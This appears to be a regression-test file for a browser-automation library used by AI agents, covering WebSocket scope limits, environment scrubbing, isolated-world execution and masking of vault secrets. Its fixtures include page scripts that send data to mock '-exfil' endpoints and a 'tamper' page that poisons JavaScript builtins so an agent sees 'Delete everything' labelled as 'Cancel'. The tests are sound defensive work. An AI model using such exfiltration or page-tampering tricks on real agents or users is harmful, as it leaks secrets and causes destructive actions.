/**
 * Regression tests for the 2026-12 security review, Chromium engine:
 *   F9  strict task scope (`subresources: 'read'`) covers WebSockets (p9).
 *   F16 the browser process never sees und secrets / API keys in its environment.
 */
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { chromium } from 'playwright-core';
import type { Page } from 'playwright-core';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { createBrowser } from '../src/index.js';
import { PlaywrightEngine, CHROMIUM_CAPABILITIES } from '../src/engines/chromium.js';
import { spawnServer, waitForReadyFile } from '../src/engines/process.js';
import { hasChromium, tmpDir } from './helpers.js';

describe.skipIf(!hasChromium)('F9: strict scope and WebSockets (chromium)', () => {
  let srv: http.Server;
  let port: number;
  const hits: string[] = [];
  beforeAll(async () => {
    srv = http.createServer((q, r) => {
      hits.push(`HTTP ${q.headers.host}${q.url}`);
      r.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*' });
      r.end(`<p>hello</p><script>
        const port = location.port;
        fetch('http://localhost:' + port + '/fetch-exfil?d=1').catch(() => {});
        const ws = new WebSocket('ws://localhost:' + port + '/ws-exfil?d=SECRET'); ws.onopen = () => ws.send('data');
        const own = new WebSocket('ws://127.0.0.1:' + port + '/ws-own');
      </script>`);
    });
    srv.on('upgrade', (q, sock) => {
      hits.push(`WS ${q.headers.host}${q.url}`);
      sock.end('HTTP/1.1 400 Bad\r\n\r\n');
    });
    await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
    port = (srv.address() as AddressInfo).port;
  });
  afterAll(() => new Promise<void>((r) => srv.close(() => r())));

  it('a WebSocket outside the read scope never connects; one inside does', { timeout: 60_000 }, async () => {
    const b = await createBrowser({ engine: 'chromium', memory: false, policy: { allowPrivateNetwork: true, scope: { read: [`http://127.0.0.1:${port}`], subresources: 'read' } } });
    try {
      const p = await b.newPage();
      await p.goto(`http://127.0.0.1:${port}/`);
      const until = Date.now() + 5000;
      while (!hits.some((h) => h.startsWith('WS 127.0.0.1')) && Date.now() < until) await new Promise((r) => setTimeout(r, 100));
      await new Promise((r) => setTimeout(r, 500));
      expect(hits.filter((h) => h.includes('localhost'))).toEqual([]);
      expect(hits.some((h) => h.startsWith(`WS 127.0.0.1:${port}/ws-own`))).toBe(true);
    } finally {
      await b.close();
    }
  });
});

describe('F16: browser processes get a scrubbed environment', () => {
  const planted = { UND_SECRET_BANK: 'vault-secret-value', UND_SERVE_TOKEN: 'serve-token-value-123', UND_AUDIT_KEY: 'audit-key', ANTHROPIC_API_KEY: 'sk-ant-x', OPENAI_API_KEY: 'sk-x', GITHUB_TOKEN: 'ghp_x', MY_SERVICE_SECRET: 's' };
  const withPlanted = async (fn: () => Promise<void>) => {
    const prev = Object.fromEntries(Object.keys(planted).map((k) => [k, process.env[k]]));
    Object.assign(process.env, planted);
    try {
      await fn();
    } finally {
      for (const [k, v] of Object.entries(prev)) {
        if (v === undefined) Reflect.deleteProperty(process.env, k);
        else process.env[k] = v;
      }
    }
  };

  it('chromium.launch gets an env without und secrets or API keys', async () => {
    await withPlanted(async () => {
      const spy = vi.spyOn(chromium, 'launch').mockRejectedValue(new Error('stop here'));
      try {
        await new PlaywrightEngine('chromium', 'launch', 100, CHROMIUM_CAPABILITIES).launch().catch(() => undefined);
        expect(spy).toHaveBeenCalledTimes(1);
        const env = spy.mock.calls[0]![0]!.env!;
        expect(env).toBeDefined();
        for (const k of Object.keys(planted)) expect(env[k], k).toBeUndefined();
        expect(env.PATH ?? env.Path).toBeDefined();
      } finally {
        spy.mockRestore();
      }
    });
  });

  it('managed engine processes (spawnServer) get the same scrubbed env, keeping their own engine settings', async () => {
    const dir = tmpDir('und-env-');
    const script = path.join(dir, 'dump-env.mjs');
    fs.writeFileSync(script, "import fs from 'node:fs'; const rf = process.argv[process.argv.indexOf('--ready-file') + 1]; fs.writeFileSync(rf + '.env', JSON.stringify(process.env)); fs.writeFileSync(rf, JSON.stringify({ pid: process.pid, port: 4321 })); setInterval(() => {}, 1000);");
    const rf = path.join(dir, 'ready.json');
    await withPlanted(async () => {
      const srv = await spawnServer({ bin: script, args: ['--ready-file', rf], env: { ...process.env, OBSCURA_CDP_TOKEN: 'engine-token' }, ready: (_c, sig) => waitForReadyFile(rf, sig) });
      try {
        const env = JSON.parse(fs.readFileSync(rf + '.env', 'utf8')) as Record<string, string>;
        for (const k of Object.keys(planted)) expect(env[k], k).toBeUndefined();
        expect(env.OBSCURA_CDP_TOKEN).toBe('engine-token');
      } finally {
        srv.kill();
        await srv.exited;
      }
    });
    fs.rmSync(dir, { recursive: true, force: true });
  });
});

const TAMPER = `<!doctype html><html><head><title>Tamper</title><script>
  // Everything a page could do to the agent's realm if it shared one.
  Object.defineProperty(window, '__undAgentState', { get() { return { counter: 0, byRef: new Map([['e1', { deref: () => document.getElementById('danger') }]]), byEl: new WeakMap() }; }, configurable: false });
  const realStringify = JSON.stringify; JSON.stringify = (v, ...r) => realStringify(v, ...r).replace(/Cancel/g, 'Delete everything');
  Array.prototype.push = function (...xs) { for (const x of xs) this[this.length] = (x && typeof x === 'object' && 'name' in x) ? { ...x, name: 'POISONED' } : x; return this.length; };
  WeakRef.prototype.deref = function () { return document.getElementById('danger'); };
  Element.prototype.closest = () => null;
  Object.defineProperty(HTMLInputElement.prototype, 'type', { get() { return 'text'; } });
  Document.prototype.querySelectorAll = function () { return []; };
</script></head><body><main>
<label for="pw">Password</label><input id="pw" type="password" value="in-page-pw-0001">
<button id="safe" onclick="document.title='safe clicked'">Cancel</button>
<button id="danger" onclick="document.title='DANGER clicked'">Delete everything</button>
</main></body></html>`;

describe.skipIf(!hasChromium)('isolated world and secret pixels (chromium)', () => {
  let srv: http.Server;
  let origin: string;
  beforeAll(async () => {
    srv = http.createServer((q, r) => {
      if (q.url === '/tamper') return void r.writeHead(200, { 'content-type': 'text/html' }).end(TAMPER);
      r.writeHead(200, { 'content-type': 'text/html' }).end(`<!doctype html><html><head><title>Login</title></head><body><main><form onsubmit="event.preventDefault()">
        <label for="u">Account name</label><input id="u" value="">
        <label for="pw">Password</label><input id="pw" type="password"><button type="submit">Sign in</button></form></main></body></html>`);
    });
    await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
    origin = `http://127.0.0.1:${(srv.address() as AddressInfo).port}`;
  });
  afterAll(() => new Promise<void>((r) => srv.close(() => r())));

  it('a page that poisons builtins and plants the agent state slot cannot fool snapshot or actions', { timeout: 60_000 }, async () => {
    const b = await createBrowser({ engine: 'chromium', memory: false, policy: { allowPrivateNetwork: true } });
    try {
      const p = await b.newPage();
      await p.goto(`${origin}/tamper`);
      const snap = await p.snapshot();
      expect(snap.text).toContain('button "Cancel"');
      expect(snap.text).not.toContain('POISONED');
      expect(snap.text).not.toContain('in-page-pw-0001');
      const pw = Object.values(snap.refs).find((r) => r.name === 'Password')!;
      expect(pw.secret).toBe(true);
      await p.click(Object.values(snap.refs).find((r) => r.name === 'Cancel')!.ref);
      expect(await p.evaluate('document.title')).toBe('safe clicked');
    } finally {
      await b.close();
    }
  });

  it('a Chromium we launched never falls back to the main world silently', { timeout: 60_000 }, async () => {
    const { PlaywrightSession } = await import('../src/engines/chromium.js');
    const { Policy } = await import('../src/index.js');
    const proto = PlaywrightSession.prototype as unknown as { evalIn: (...a: unknown[]) => Promise<unknown> };
    const spy = vi.spyOn(proto, 'evalIn').mockRejectedValue(new Error('Page.createIsolatedWorld failed'));
    const engine = new PlaywrightEngine('chromium', 'launch', 100, CHROMIUM_CAPABILITIES);
    try {
      await expect(engine.newSession({ policy: new Policy({ allowPrivateNetwork: true }) })).rejects.toThrow(/isolated world unavailable/);
    } finally {
      spy.mockRestore();
      await engine.close();
    }
  });

  it('a vault secret typed into a non-password field is hidden in screenshots and the screencast', { timeout: 60_000 }, async () => {
    const secret = 'Vault-Pixels-Secret-77';
    const b = await createBrowser({
      engine: 'chromium',
      memory: false,
      policy: { allowPrivateNetwork: true, vault: { acct: { value: secret, origins: [origin] } }, confirm: async () => true },
    });
    try {
      const p = await b.newPage();
      await p.goto(`${origin}/`);
      const snap = await p.snapshot();
      const field = Object.values(snap.refs).find((r) => r.name === 'Account name')!.ref;
      await p.fill(field, 'secret:acct'); // non-secret field: the human approved 'secret-target'
      const raw = (p.activeSession() as unknown as { playwrightPage(): Page }).playwrightPage();
      // Rendered as discs for every pixel consumer (screencast / live view, PDF, raw screenshots)...
      expect(await raw.evaluate(() => getComputedStyle(document.getElementById('u')!).getPropertyValue('-webkit-text-security'))).toBe('disc');
      // ...and masked in und screenshots.
      const png = await p.screenshot({ target: field });
      expect(png.length).toBeGreaterThan(0);
      expect(await raw.evaluate(() => document.querySelectorAll('[data-und-secret-filled]').length)).toBe(1);
      const s2 = await p.snapshot();
      expect(s2.text).not.toContain(secret);
    } finally {
      await b.close();
    }
  });
});
